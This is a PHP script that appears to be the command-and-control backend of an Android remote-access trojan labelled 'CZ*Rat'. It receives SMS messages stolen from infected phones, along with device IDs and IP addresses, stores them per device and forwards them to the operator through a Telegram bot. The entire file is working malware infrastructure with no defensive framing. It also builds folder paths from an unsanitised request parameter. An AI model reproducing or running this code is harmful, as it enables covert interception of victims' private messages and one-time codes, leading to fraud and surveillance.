<?php
require_once 'config.php';

$text = $_GET['text'] ?? $_POST['text'] ?? '';
$from = $_GET['from'] ?? $_POST['from'] ?? '';
$name = $_GET['name'] ?? $_POST['name'] ?? 'ناشناس';
$ip = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1/';
$androidId = $_GET['androidId'] ?? $_POST['androidId'] ?? '';

if (empty($text) || empty($from)) {die('Missing parameters');}

$message = "📩 #NewMessage\n";
$message .= "from: $name ($from)\n";
$message .= "Text: \n$text\n\n-------------\n";
if (!empty($androidId)) { $message .= "User: $androidId\nIp: $ip\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>"; }

$datafile = $message;
$deviceDir = DATA_DIR . $androidId . '/';
if (!file_exists($deviceDir)) { mkdir($deviceDir, 0755, true); }
file_put_contents($deviceDir . "NewSms-" . $androidId . '.txt', $datafile);


if (!empty(PARENT_CHAT_ID)) {
    $url = API."sendMessage";
    $postData = ['chat_id' => PARENT_CHAT_ID,'text' => $message,"parse_mode" => "HTML"];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}

echo 'OK';